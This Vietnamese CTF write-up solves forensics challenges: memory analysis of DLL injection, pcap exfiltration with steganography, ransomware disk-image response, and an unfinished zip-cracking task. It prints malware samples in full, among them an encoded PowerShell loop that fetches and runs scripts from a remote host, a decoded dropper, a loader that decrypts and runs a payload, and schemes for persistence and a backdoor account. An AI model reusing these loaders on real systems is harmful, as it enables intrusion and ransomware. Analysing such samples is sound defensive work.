5480    svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceAndNoImpersonation
5576    dasHost.exe     dashost.exe {525d7da6-4977-4836-bf2b51fd97c68474}
4788    MSASCuiL.exe    "C:\Program Files\Windows Defender\MSASCuiL.exe"
3292    vmtoolsd.exe    "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe" -n vmusr
5920    OneDrive.exe    -
3528    OneDrive.exe    -
5388    dllhost.exe     C:\Windows\system32\DllHost.exe /Processid:{49F6E667-6658-4BD1-9DE9-6AF87F9FAF85}
1640    CmWebAdmin.exe  -
6124    CodeMeter.exe   "C:\Program Files\CodeMeter\Runtime\bin\CodeMeter.exe"
3196    CodeMeterCC.ex  "C:\Program Files\CodeMeter\Runtime\bin\CodeMeterCC.exe" /q
5624    FTK Imager.exe  "C:\Program Files\AccessData\FTK Imager\FTK Imager.exe"
3928    InstallAgent.e  C:\Windows\System32\InstallAgent.exe -Embedding
1732    InstallAgentUs  C:\Windows\System32\InstallAgentUserBroker.exe -Embedding
4956    WmiPrvSE.exe    C:\Windows\system32\wbem\wmiprvse.exe
836     svchost.exe     C:\Windows\System32\svchost.exe -k smphost
444     SkypeHost.exe   -
824     SearchUI.exe    -
4416    svchost.exe     C:\Windows\System32\svchost.exe -k wsappx
4048    TrustedInstall  C:\Windows\servicing\TrustedInstaller.exe
5084    TiWorker.exe    C:\Windows\winsxs\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.14393.0_none_36d3ccc3ddfd1ecb\TiWorker.exe -Embedding
1472    updateservice.  "C:\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe"
2608    powershell.exe  powershell -WindowStyle Hidden -NonInteractive -enc JABoAD0AJwBoAHQAdABwADoALwAvADIAMwAuADkALgAyADYALgAxADAAMAA6ADgAMAA4ADAAJwA7ACQAaQBkAD0AWwBTAHkAcwB0AGUAbQAuAEQAaQBhAGcAbgBvAHMAdABpAGMAcwAuAFAAcgBvAGMAZQBzAHMAXQA6ADoARwBlAHQAQwB1AHIAcgBlAG4AdABQAHIAbwBjAGUAcwBzACgAKQAuAEkAZAA7AHcAaABpAGwAZQAoACQAdAByAHUAZQApAHsAdAByAHkAewAkAHcAYwA9AE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ADsAJAB3AGMALgBIAGUAYQBkAGUAcgBzAC4AQQBkAGQAKAAnAFUAcwBlAHIALQBBAGcAZQBuAHQAJwAsACcATQBvAHoAaQBsAGwAYQAvADUALgAwACAAKABXAGkAbgBkAG8AdwBzACAATgBUACAAMQAwAC4AMAA7ACAAVwBpAG4ANgA0ADsAIAB4ADYANAApACAAQQBwAHAAbABlAFcAZQBiAEsAaQB0AC8ANQAzADcALgAzADYAIAAoAEsASABUAE0ATAAsACAAbABpAGsAZQAgAEcAZQBjAGsAbwApACAAQwBoAHIAbwBtAGUALwAxADAAOQAuADAALgAwAC4AMAAgAFMAYQBmAGEAcgBpAC8ANQAzADcALgAzADYAJwApADsAJAByAD0AJAB3AGMALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAkAGgAKwAnAC8AYQBwAGkALwB1AHAAZABhAHQAZQA/AHAAaQBkAD0AJwArACQAaQBkACkAOwBpAGYAKAAkAHIAKQB7AEkARQBYACAAJAByAH0AfQBjAGEAdABjAGgAewB9ADsAUwB0AGEAcgB0AC0AUwBsAGUAZQBwACAANgAwAH0A
4232    conhost.exe     \??\C:\Windows\system32\conhost.exe 0x4
5276    notepad.exe     "C:\Windows\System32\notepad.exe"
3844    audiodg.exe     C:\Windows\system32\AUDIODG.EXE 0x370
4936    cmd.exe "C:\Windows\system32\cmd.exe"
5708    conhost.exe     \??\C:\Windows\system32\conhost.exe 0x4
3780    go-winpmem.exe  C:\Windows\Temp\go-winpmem.exe  acquire C:\Users\KanroRikaKemem\Desktop\memdump.raw
5524    dllhost.exe     -
```
Kết quả từ windows.info cho thấy máy nạn nhân chạy Windows 10 x64 build 14393. Nhìn xuống cuối danh sách tiến trình trong pstree, có ngay một cụm tiến trình cực kỳ nổi bật chạy vào lúc 01:26:07 UTC ngày 2026-11-17:
```
1472  updateservice.exe  "C:\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe"
* 2608  powershell.exe   powershell -WindowStyle Hidden -NonInteractive -enc JABoAD0AJwBoAHQAdABw...
** 4232 conhost.exe
* 5276  notepad.exe      "C:\Windows\System32\notepad.exe"
```

Có thể thấy tiến trình độc hại đang chạy từ thư mục ``AppData\Roaming\Microsoft\Windows\`` chính là ``updateservice.exe`` (Q1). Nó spawn ra một tiến trình hợp pháp của Windows là notepad.exe (PID 5276) để làm đích inject DLL

Vậy ans câu 1 là ``updateservice.exe``

![image](images/010-Hk2UUwtZmg.webp)

- câu 2: Một process hợp pháp của Windows đã bị chọn làm nạn nhân để inject DLL vào. Tên process đó là gì?
     (chỉ tên file, vd: explorer.exe)
     
Từ đoạn trên có thể thấy nó spawn ra một tiến trình hợp pháp của Windows là notepad.exe (PID 5276) để làm đích inject DLL (Q2)

Vậy ans c2 là : ``notepad.exe``

![image](images/011-SJzC8PKWXx.webp)

- câu 3: Kỹ thuật được sử dụng là Classic DLL Injection. Hàm Windows API nào được truyền vào CreateRemoteThread để thực hiện việc load DLL vào process đích?
     (chỉ tên hàm, vd: GetCommandLineA)
     
Với kỹ thuật Classic DLL Injection, hàm truyền vào CreateRemoteThread thường là LoadLibraryA hoặc LoadLibraryW. Để biết chắc chắn chương trình dùng bản ANSI (A) hay Unicode (W), mình dump file thực thi updateservice.exe từ bộ nhớ của PID 1472 ra để kiểm tra:
```
mkdir dumped
python $vol -f memdump.raw -o dumped windows.dumpfiles --pid 1472
```
Mở file updateservice.exe.img vừa dump để disassemble phần code thực hiện injection (đoạn gọi OpenProcess→ VirtualAllocEx → WriteProcessMemory → GetModuleHandleA → GetProcAddress → CreateRemoteThread), ta thấy trước khi cấp phát bộ nhớ bằng VirtualAllocEx, chương trình tính kích thước chuỗi đường dẫn DLL bằng lệnh:
```
lea r14, [r14*2 + 0x2]
```
Việc nhân đôi độ dài chuỗi (* 2 + 2 byte null terminator) chứng tỏ đường dẫn DLL được ghi sang notepad.exe dưới dạng chuỗi rộng UTF-16LE (wchar_t). Do đó hàm API được truyền vào CreateRemoteThread chắc chắn là bản Unicode LoadLibraryW. 
(Đoạn này hơi AI tí vì không rõ mặt lý thuyết lắm hihi)

Vậy ans c3 là : ``LoadLibraryW``

![image](images/012-rJqe_DYZXe.webp)

- câu 4: DLL độc hại sau khi hoàn thành nhiệm vụ đã tự xóa mình khỏi PEB của process bị nhiễm, khiến 'dlllist' không còn thấy nó nữa. Plugin Volatility nào có thể phát hiện DLL bị ẩn này bằng cách đối chiếu PEB list với VAD?
     (chỉ tên plugin, vd: pstree)

Khi một DLL tự ngắt liên kết (unlink) khỏi 3 danh sách liên kết trong PEB (InLoadOrderModuleList, InInitializationOrderModuleList, InMemoryOrderModuleList), plugin dlllist sẽ không còn liệt kê được nó nữa. Tuy nhiên, vùng ánh xạ file của DLL vẫn còn nguyên trong cấu trúc VAD (Virtual Address Descriptor) ở kernel. Plugin Volatility chuyên đối chiếu 3 danh sách PEB với cây VAD để lật mặt các DLL bị ẩn chính là ldrmodules.

Vậy ans c4 : ``ldrmodules``

![image](images/013-SkFmdPFW7x.webp)

- Câu 5 : Dùng plugin ở câu 4 để kiểm tra process bị inject. Tên file DLL độc hại là gì?
     (chỉ tên file, vd: evil.dll)
Áp dụng ngay plugin ldrmodules lên tiến trình nạn nhân notepad.exe (PID 5276):

![image](images/014-H1rv_DFWXx.webp)
Trong bảng kết quả, ta thấy một DLL bất thường nằm trong thư mục Temp có cả 3 cột InLoad, InInit, InMem đều là False:
> 5276  notepad.exe  0x7ff963a60000  False  False  False  \Users\KANROR~1\AppData\Local\Temp\WindowsDefender_x64.dll

Vậy ans c5 là ``WindowsDefender_x64.dll``

![image](images/015-BJtsOPFWXe.webp)

- Câu 6: DLL độc hại sau khi chạy đã thiết lập kết nối mạng tới một máy chủ bên ngoài. Địa chỉ IP và port của máy chủ đó là gì?
     (định dạng: x.x.x.x:port)
đề hỏi địa chỉ máy chủ mà DLL độc hại kết nối tới thì mình dump các file của PID 5276 để lấy ra WindowsDefender_x64.dll:

![image](images/016-H1syFDKWXe.webp)

Phân tích mã máy trong WindowsDefender_x64.dll.img, ở hàm luồng chính trước khi gọi inet_pton, htons và connect, địa chỉ IP được dựng dạng stack string thành 3 đoạn ghép lại: 
> mov DWORD PTR [rbp+0x100], 0x392e3332   ; "23.9"
> mov DWORD PTR [rbp+0x104], 0x2e36322e   ; ".26."
> mov DWORD PTR [rbp+0x108], 0x00303031   ; "100\0"
> ...
> mov ecx, 0x115c                         ; 0x115c = 4444
> call htons

Như vậy địa chỉ IP là 23.9.26.100 và port là 0x115c = 4444 (khác với port 8080 của PowerShell).
Vậy ans c6 là ``23.9.26.100:4444``

![image](images/017-ByyQYwtb7l.webp)

- câu 7 : DLL độc hại đã quét Desktop và đọc một file nhạy cảm có chứa thông tin truy cập vào memory. Tên file đó là gì?
     (chỉ tên file, vd: secret.txt)
Kiểm tra các file handle đang được notepad.exe (PID 5276) giữ mở bằng windows.handles: 

![image](images/018-H1pBtPFZQe.webp)

Kết quả liệt kê 6 file .txt trên Desktop mà WindowsDefender_x64.dll đã quét và mở ra đọc vào bộ nhớ: backup_info.txt, confidential.txt, LICENSE.txt, meeting_notes.txt, report_oct2025.txt, todo.txt.

Các file này đều đã được trích xuất sẵn vào thư mục dumped khi ta chạy windows.dumpfiles --pid 5276 ở câu 6. Đọc nội dung file SharedCacheMap.confidential.txt.vacb, ta thấy dòng Trang thai: CONFIDENTIAL, mục 3. Thong tin truy cap và đồng thời tìm được luôn Flag Piece 1:

![image](images/019-H1tL5wFZQx.webp)

ans c7 ``confidential.txt`` và Flag Piece 1: ``KCSC{Cr3O_qu3_F0r_``

![image](images/020-S1IicvKZmg.webp)

- câu 8: Bên trong process bị inject ở câu 2, có một vùng nhớ bất thường được sử dụng để chứa code độc hại. Plugin Volatility nào liệt kê tự động các vùng nhớ như vậy?
     (chỉ tên plugin, vd: pstree)
Plugin chuyên dùng trong Volatility để tự động quét các vùng nhớ cấp phát riêng (Private Memory) có quyền thực thi bất thường như PAGE_EXECUTE_READWRITE (RWX) và không ánh xạ tới file hợp lệ trên đĩa là malfind. Khi chạy thử: 

![image](images/021-HJ465PKbQe.webp)
Kết quả chỉ thẳng ra vùng nhớ 0x195fbe90000 - 0x195fbe90fff mang quyền PAGE_EXECUTE_READWRITE chứa đoạn shellcode x64 mở đầu bằng fc 48 83 e4 f0 e8 00 00 00 00....
vậy ans c8 là ``malfind``

![image](images/022-BJayiwFWmg.webp)

- câu 9 :  Process độc hại đã ghi một giá trị vào Registry để tự động khởi động lại sau khi hệ thống restart. Tên của giá trị Registry đó là gì?
     (chỉ tên value, vd: MyApp)
     
Cơ chế tự khởi động phổ biến nhất của malware trên Windows là ghi thêm một giá trị vào khóa Software\Microsoft\Windows\CurrentVersion\Run. Mình kiểm tra khóa này bằng windows.registry.printkey: 

![image](images/023-ByBzivtZmg.webp)
Trong hive C:\Users\KanroRikaKemem\ntuser.dat, ngay đúng thời điểm tấn công 2026-11-17 01:26:08 UTC có một giá trị REG_SZ được tạo mới:
> Name: WindowsUpdateService
> Data: C:\Users\KanroRikaKemem\AppData\Roaming\Microsoft\Windows\updateservice.exe

Vậy ans c9 là ``WindowsUpdateService``

![image](images/024-BkDHsDKbme.webp)

- câu 10:  Process độc hại ở câu 1 đã spawn một process phụ để duy trì một kênh liên lạc thứ hai. Command đầy đủ của process đó được lưu lại trong bộ nhớ của chính nó. Tên process đó là gì?
 
(chỉ tên file, vd: cmd.exe)
Quay lại kết quả của windows.pstree và windows.cmdline ở đầu bài, ta thấy updateservice.exe (PID 1472) đã spawn tiến trình con powershell.exe (PID 2608) với dòng lệnh mã hóa Base64 đầy đủ còn lưu trong bộ nhớ:
`powershell -WindowStyle Hidden -NonInteractive -enc JABoAD0AJwBoAHQAdABwADoALwAvADIAMwAuADkALgAyADYALgAxADAAMAA6ADgAMAA4ADAAJwA...`
Giải mã chuỗi Base64 (UTF-16LE) này sẽ ra vòng lặp cứ 60 giây tải script từ `http://23.9.26.100:8080/api/update?pid=<PID>` về thực thi bằng IEX — đúng là kênh liên lạc thứ hai để duy trì quyền kiểm soát.
    
Vậy ans c10 là `powershell.exe`

![image](images/025-S1miiPYbQe.webp)

Ghép full flag : `KCSC{Cr3O_qu3_F0r_3s_mUY_1nt3r3s4nt3_.-.}`
    
# 3.Éc Fiu Chey Sềnh
500
easy

t0b1
1 (100% liked) 0

Tôi và một aling (một người bạn giấu tên) rất thích chơi cờ vua, nhưng vì tôi đã thắng a ấy quá nhiều, nên tôi đã lưu lại 1 chuỗi nước đi của mình, và encode nó, vô tình bị kẻ xấu leak ra và tuồng ra ngoài cùng với các dữ lieu quan trọng khác bang các kỹ thuật exfiltration data, là 1 chuyên gia an ninh mạng tôi cần bạn khôi phục lại các dữ lieu đó cho tôi.

Flag được chia thành 3 mảnh khác nhau

format: KCSC{}

password archive: firstthingforplayer
View Hint: hint

chess steg
https://ctf.kcsc.vn/files/edb9bb1a5b25a87ae9d970b2751b1e33/chall.zip?token=eyJ1c2VyX2lkIjoxLCJ0ZWFtX2lkIjpudWxsLCJmaWxlX2lkIjoxMX0.ayvQxQ.vpcWyV1RVTXh0Xr8fROWRkCWOJ4

Giải nén đc 1 file pcap 

![image](images/026-ryOwAwFWml.webp)
Mở file lên thống kê nhanh các giao thức và cặp IP giao tiếp (chủ yếu giữa máy nạn nhân 192.168.137.133 và máy kẻ tấn công 192.168.137.132), ta thấy ngay 4 kênh tuồn dữ liệu (exfiltration) tách biệt hoàn toàn: một luồng DNS khổng lồ tới tên miền giả mạo g00gle.com (310,008 gói), một luồng ICMP Echo Request (1,754 gói), một luồng HTTP trên port 8000, và một luồng TCP thô trên port 9001.

![image](images/027-BylRfB9Wme.webp)
Quan sát các truy vấn DNS gửi tới 192.168.137.132 (port 53), tên miền truy vấn đều tuân theo một quy luật rất gọn gàng:

```
c070ef02.000000.310008.77MP7YAACBFEMSKGAAAQCAAAAEAACAAA77NQAQYAAEAQCAIBAEAQCAIBAEAQCAI.g00gle.com
c070ef02.000001.310008.BAEAQCAIBAEAQCAIBAEAQCAIBAEAQCAIBAEAQCAIBAEAQCAIBAEAQCAIBAEAQCA.g00gle.com
...
c070ef02.310007.310008.D3H474H7QJ77WI=.g00gle.com
```

Ở đây c070ef02 là session ID, phần thứ hai là số thứ tự gói từ 000000 đến 310007 (trên tổng 310008 gói), còn phần thứ tư chính là dữ liệu đã mã hóa Base32. Viết nhanh một đoạn script Python lọc hết các truy vấn DNS tới g00gle.com, sắp xếp theo chỉ số rồi nối lại và decode Base32, mình thu được một bức ảnh

![image](images/028-Hk4j7H9bmg.webp)

Kiểm tra nhanh metadata bằng exiftool hay dữ liệu dư sau FFD9 đều không thấy gì bất thường nên thử sang 1 kỹ thuật giấu tin là ``steghide`` với gợi ý từ AI thì đem file đi crack nhanh bằng ``stegseek`` kèm bộ từ điển ``rockyou.txt``

![image](images/029-Sync4H9W7x.webp)

Stegseek trả về mk là sunshine và trích xuất được 1 file ảnh ẩn là ``Is_this_frag.jpg`` 

![image](images/030-SytyHHqb7x.webp)

Trong ảnh có mảnh đầu của flag : ``KCSC{w0w_u_kn0w_4ll_0f``

Chuyển sang luồng TCP port 8000, ta bắt gặp đúng một request HTTP POST

![image](images/031-HJjHrrq-ml.webp)
Được 1 đoạn mã ``9M5sEeHd742SkpE7JN`` và đem lên cyberchef decode

![image](images/032-BkoYrS9b7l.webp)
Được mảnh tiếp là ``d4t4_thr0ght_``

Kiểm tra trong pcap thì còn 1 luồng TCP tới port 9001 là có 1 gói tin mang 1 đoạn mã b64

![image](images/033-H1RJUHcbQl.webp)
![image](images/034-rkZZUBcbQl.webp)
Decode ra được 1 đoạn mã khá lạ ; xem lại đề bài thì có 1 hint là chess steg(giấu dữ liệu vào chỉ số các nước đi hợp lệ trong cờ vua) nên thử search thì có 1 tool giải mã là [Chess Steganography](https://github.com/jes/chess-steg) 

![image](images/035-rJasLB9-mx.webp)
ra được mảnh cuối là ``4nd_st4gran0gr4phy}``

Full flag : ``KCSC{w0w_u_kn0w_4ll_0f_d4t4_thr0ght_4nd_st4gran0gr4phy}``

# 4.Thịt Heo
500
medium

t0b1
0 0

HiuHiu là một người bạn thích lập trình của tôi, dạo gần đây bạn ấy có tìm việc làm và có một người đã liên hệ với bạn ấy thông qua telegram, có 1 lần tôi ngồi nói chuyện với bạn thì thấy có một thông báo hiện ra là 1 file zip được gửi cho HiuHiu, với mô tả của người kia là bên trong có 1 tài lieu quan trọng kèm với 1 file shortcut và hướng dẫn hãy dùng file shortcut đó dễ xem tài liệu những lần sau này dễ hơn. Sau khi click thì màn hình máy tính của HiuHiu bắt đầu có các cửa sổ lạ hiện lên, sau đó là các file quan trọng đều bị mã hóa. Là một phần trong đội ứng phó sự cố bạn hãy tìm hiểu toàn bộ quá trình tấn công xảy ra và khôi phục lại dữ liệu.

Password: Kjadjkansdadkahshd

https://drive.google.com/file/d/1JwPFS6GDMA6OwC_0T2fz9_ieA5GkRobY/view?usp=sharing

![image](images/036-SkNKKIqWme.webp)
Đề bài cung cấp một disk image định dạng EnCase (artifact.E01, artifact.E02) kèm báo cáo thu thập artifact.E01.txt.

Kiểm tra qua các file thì có các thông tin cơ bản
- Máy nạn nhân: DESKTOP-8MD9RTB (Windows 10 Pro for Workstations, build 19045).
- Phân vùng hệ thống NTFS: Partition 2 (bắt đầu tại LBA 673792).
- User chính đang sử dụng: Users\LOQ.
- Thời điểm thu thập ảnh đĩa: 2026-11-23 15:25:39 UTC (22:25:39 +07).

Kiểm tra thêm bằng FTK ở user LOQ thì hàng loạt file trong Desktop, Documents, Downloads bị mã hóa với phần mở rộng .enc

![image](images/037-B1SpQw9WQx.webp)

Có 1 file ghi flag here thì xuất ra dc fake flag

![image](images/038-ryggVvcb7x.webp)

Ngoài ra có 1 file shortcut chưa bị mã hóa ở vị trí `Users\LOQ\Downloads\Plan For Project\shortcut.lnk`

![image](images/039-B1ZQVwc-7l.webp)

Đề bài nhắc đến việc “có một thông báo hiện ra là 1 file zip được gửi cho HiuHiu” qua Telegram. Trên Windows 10, lịch sử thông báo Toast được lưu trong SQLite database wpndatabase.db (`%LOCALAPPDATA%\Microsoft\Windows\Notifications\wpndatabase.db`).
Trong $Recycle.Bin, ta thấy bản sao wpndatabase.db

![image](images/040-r1K8EDqZXx.webp)
Truy vấn bảng Notification

![image](images/041-SJb28P9WQx.webp)
Có thể thấy nạn nhân tải file `Plan For Project.zip`, giải nén ra `Downloads\Plan For Project\` gồm `Diagram For Project Next Year.docx` và `shortcut.lnk`, sau đó click chạy `shortcut.lnk`

Trích xuất file `Users\LOQ\Downloads\Plan For Project\shortcut.lnk` và phân tích tĩnh (dùng LECmd, exiftool hoặc đọc chuỗi UTF-16LE trong file — không click chạy), thu được lệnh thực thi:
```
Target:    C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
Arguments: -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -EncodedCommand JABQAHIAbwBnAHIAZQBzAHMAUAByAGUAZgBlAHIAZQBuAGMAZQA9ADAA...
```
> Ngoài ra, lệnh này cũng được ghi nguyên văn trong các file PowerShell_transcript.*.txt (ví dụ PowerShell_transcript.DESKTOP-8MD9RTB.zBc6b3UZ.20261123204722.txt).

Giải mã chuỗi -EncodedCommand (Base64 → UTF-16LE),thu được PowerShell Stage-0 
```
$ProgressPreference=0;
[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
function nvRClWiAJT($s){$s[$s.Length..0]-join''};
function sDjLksFILdkrdR($s){
    $r=nvRClWiAJT $s;
    $o='';
    for($i=0;$i -lt $r.Length;$i+=2){
        try{$o+=nvRClWiAJT $r.Substring($i,2)}catch{$o+=$r.Substring($i,1)}
    };
    $o
};
$u=sDjLksFILdkrdR 's1.pr1peopdr9/ad52a7467283f4fa3e9d68e9850bb70ec58482/daw/rb0a7a713e06f24b78e6c6c646ef216baA/1r0b/tom.cntteonrcsebuhuit.gstgi//s:tpht';
$d=$env:USERPROFILE+'\AppData\Local\Temp\svc.ps1';
(New-Object Net.WebClient).DownloadFile($u,$d);
$startupPath=Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup\WindowsDefenderUpdate.lnk';
if(-not(Test-Path $startupPath)){
    ... # tìm file *.lnk và copy vào Startup để tạo persistence
};
& $d;
Start-Sleep 2;
Remove-Item $d -Force -ErrorAction SilentlyContinue
```
Giải mã URL bằng Python theo đúng logic của hàm sDjLksFILdkrdR (đảo ngược chuỗi, sau đó đảo từng cặp 2 ký tự):
```
s = 's1.pr1peopdr9/ad52a7467283f4fa3e9d68e9850bb70ec58482/daw/rb0a7a713e06f24b78e6c6c646ef216baA/1r0b/tom.cntteonrcsebuhuit.gstgi//s:tpht'
r = s[::-1]
url = ''.join(r[i:i+2][::-1] for i in range(0, len(r), 2))
print(url)
# -> https://gist.githubusercontent.com/t0b1rA/ba16f26e646c6c8eb7246fe013a7a7b0/raw/d8284c50eb70b85e9689d3efaf4837246a752ad9/dropper1.ps1
```
Dù svc.ps1 đã bị tự xóa ngay sau khi chạy, hệ thống này đã bật sẵn PowerShell ScriptBlock Logging (có thể kiểm chứng trong ConsoleHost_history.txt). Do đó toàn bộ nội dung svc.ps1 vẫn còn lưu nguyên vẹn trong Microsoft-Windows-PowerShell%4Operational.evtx dưới Event ID 4104.

Lọc Event ID 4104 tại thời điểm 2026-11-23 20:47:24 +07
```
$Url = "http://192.168.7.100:8000/94974f08-5853-41ab-938a-ae1bd86d8e51"
$PTF = "$env:temp\94974f08-5853-41ab-938a-ae1bd86d8e51"
Import-Module BitsTransfer
Start-BitsTransfer -Source $Url -Destination $PTF

# Giải mã file tải về bằng AES-128-CBC
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.KeySize = 128
$KEY = [byte[]] (0,1,1,0,0,1,1,0,0,1,1,0,1,1,0,0)
$IV  = [byte[]] (0,1,1,0,0,0,0,1,0,1,1,0,0,1,1,1)
$aes.Key = $KEY
$aes.IV  = $IV
...
[System.IO.File]::WriteAllBytes("$env:temp\tmp7102591.exe", $decD)
& "$env:temp\tmp7102591.exe"
``` 
Tóm lại, svc.ps1 dùng BITS tải payload mã hóa từ C2 nội bộ 192.168.7.100:8000, giải mã AES-128-CBC rồi ghi ra %TEMP%\tmp7102591.exe và thực thi.
Ta có 2 cách để lấy file tmp7102591.exe nguyên vẹn mà không cần kết nối mạng:

- Cách 1 (trực tiếp từ Recycle Bin): Kiểm tra metadata `$ITBLENL.exe` trong `$Recycle.Bin\S-1-5-21-1838124974-1038700111-4170374066-1000\` cho thấy đường dẫn gốc chính là C`:\Users\LOQ\AppData\Local\Temp\tmp7102591.exe`. Vì vậy file `$RTBLENL.exe (19,308,167 bytes)` chính là binary Stage-2 đã giải mã.
- Cách 2: Lấy file `Users\LOQ\AppData\Local\Temp\94974f08-5853-41ab-938a-ae1bd86d8e51` và giải mã AES-128-CBC

Quan sát phần output in ra trong PowerShell_transcript_204722.txt (có dạng Python dict {'hostname': 'DESKTOP-8MD9RTB', ...} và lỗi HTTPConnectionPool), đồng thời kiểm tra cuối file PE thấy chữ ký MEI\x0c\x0b\x0a\x0b\x0e (python312.dll), ta xác định tmp7102591.exe được đóng gói bằng PyInstaller (Python 3.12).

Dùng `pyinstxtractor` (hoặc script Python đọc cấu trúc CArchive TOC của PyInstaller) để giải nén tĩnh binary, ta trích xuất được file entry chính: `stage2.pyc` (39,810 bytes).

Đọc các code object và hằng số (marshal.loads / dis / pycdc) trong stage2.pyc, ta nắm được toàn bộ hành vi của mã độc:

```
Thu thập thông tin & Persistence:
Enviroment.collect_info_system(): lấy hostname, username, IP, OS.
Schedule_Task(): chạy schtasks /create /tn "MicrosoftUpdateDaily" /tr "<exe>" /sc onlogon /rl highest /f (báo lỗi exit status 1 do không có quyền Administrator).
registry_run(): thêm khóa Run HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WinUpdateService.
create_backdoor_user(): tạo tài khoản backdoor liem với mật khẩu Manchester_is_Red và thêm vào nhóm Administrators.
Đánh cắp dữ liệu (Exfiltration):
Scan_file_in_directory() quét Desktop, Documents, Downloads tìm các file có đuôi: .txt, .docx, .xlsx, .pdf, .png, .jpg, .jpeg, .zip.
Send_HTTP_post() gửi HTTP POST (multipart file) lên C2 http://192.168.7.100:8000/upload (lưu lượng này cũng có thể thấy trong Users\LOQ\Documents\challenge.pcapng).
Mã hóa dữ liệu (Ransomware – walk_encrypt & encrypted):
Hàm generate_key():
python
def generate_key():
    secret = "glory_glory_ManchesterUnited_champions"
    return hashlib.sha256(secret.encode("utf-8")).digest()  # 32 bytes -> AES-256
Hàm encrypted(file_path, output_path):
Sinh iv = os.urandom(16).
Pad dữ liệu theo chuẩn PKCS7 (block_size = 16).
Mã hóa bằng AES-256-CBC.
Ghép iv + encrypted_data, encode Base64, ghi ra file <tên_file>.enc và xóa (unlink) file gốc.
```
(Đoạn này ném cho AI vì không rõ cách `stage2.pyc` hoạt động ) 

Dựa vào đoạn hoạt động đó thì nhờ AI gen luôn script để giải mã 
```
import os, base64, hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = hashlib.sha256(b"glory_glory_ManchesterUnited_champions").digest()

def decrypt_file(src_path, dst_path):
    raw = open(src_path, "rb").read()
    ct = base64.b64decode(raw)
    iv, enc = ct[:16], ct[16:]
    pt = unpad(AES.new(KEY, AES.MODE_CBC, iv).decrypt(enc), AES.block_size)
    with open(dst_path, "wb") as f:
        f.write(pt)
```

![image](images/042-HyAjuD9W7g.webp)
Sau khi giải mã toàn bộ các file .enc, mọi file đều khôi phục đúng magic header ban đầu (PNG, JPG, PDF, DOCX, ZIP, TXT) ; kiểm tra các ảnh thì toàn fan MU trong đó file future.png có flag

![future](images/043-HJMveYv9ZXx.webp)

Flag: `KCSC{1ntr0dUcT10n_t0_b4s1c_DFIR}`

# 5.Zip Zip
496

t0b1
0 0

Crack file zip để lấy flag

Format: KCSC{}
View Hint: hint

https://www.rfc-editor.org/rfc/rfc1951.html#page-3

https://ctf.kcsc.vn/files/91d71aaa5f38a19a8860f215db3767b0/if_u_known_u_known.zip?token=eyJ1c2VyX2lkIjoxLCJ0ZWFtX2lkIjpudWxsLCJmaWxlX2lkIjoxM30.ayvQQg.xDtV4EUrBR4ZSuUlZWLFm-LiP3M

Như mô tả thì chall cho 1 `if_u_known_u_known.zip` và cần crack được password để lất được flag

dựa vào hint thì nội dung trong Trang 3 của RFC 1951 gồm phần cuối mục 1.1 và các mục 1.2 → 1.5

```
Cuối mục 1.1 (Purpose):

Nêu mục tiêu tương thích với định dạng gzip phổ biến.
Nêu những gì định dạng DEFLATE không cố làm (không hỗ trợ truy cập ngẫu nhiên vào dữ liệu nén; không tối ưu riêng cho dữ liệu đặc thù như ảnh raster).
Đoạn gợi ý mấu chốt của bài:

"A simple counting argument shows that no lossless compression algorithm can compress every possible input data set. For the format defined here, the worst case expansion is 5 bytes per 32K-byte block, i.e., a size increase of 0.015% for large data sets. English text usually compresses by a factor of 2.5 to 3; executable files usually compress somewhat less; graphical data such as raster images may compress much more."

Tạm dịch: Không có thuật toán nén không mất dữ liệu nào nén được mọi tập dữ liệu đầu vào. Với định dạng DEFLATE, trường hợp tệ nhất dữ liệu sẽ phình thêm 5 byte cho mỗi block 32KB (tăng khoảng 0,015% với dữ liệu lớn) — chính là cơ chế Stored Block (không nén) có 5 byte header (BFINAL/BTYPE + LEN + NLEN) rồi giữ nguyên dữ liệu gốc phía sau.

Mục 1.2 (Intended audience): Đối tượng đọc là lập trình viên xây dựng bộ nén/giải nén DEFLATE, cần kiến thức cơ bản về xử lý bit/byte (biết thêm Huffman coding thì càng tốt).

Mục 1.3 (Scope): Phạm vi tài liệu mô tả cách biểu diễn chuỗi byte thành chuỗi bit (thường ngắn hơn) và cách đóng gói chuỗi bit đó thành byte.

Mục 1.4 (Compliance): Quy định bộ giải nén chuẩn phải giải nén được mọi dữ liệu tuân thủ đặc tả, và bộ nén chuẩn phải tạo ra dữ liệu tuân thủ đặc tả.

Đầu mục 1.5 (Definitions of terms and conventions used): Định nghĩa khái niệm Byte (8 bit lưu/truyền như một đơn vị, tương đương 1 octet).
```

Đọc không rõ lắm nhưng search thử thì AI nói rằng đây là hướng tấn công **Known-Plaintext Attack (KPA)** của Biham–Kocher bằng `bkcrack`. Kỹ thuật này chỉ cần biết trước tối thiểu 12 byte plaintext liên tiếp của một file bên trong archive là có thể khôi phục 3 khóa nội bộ `(X, Y, Z)` mà không cần brute-force mật khẩu.

Còn tiếp ..... chưa giải xong
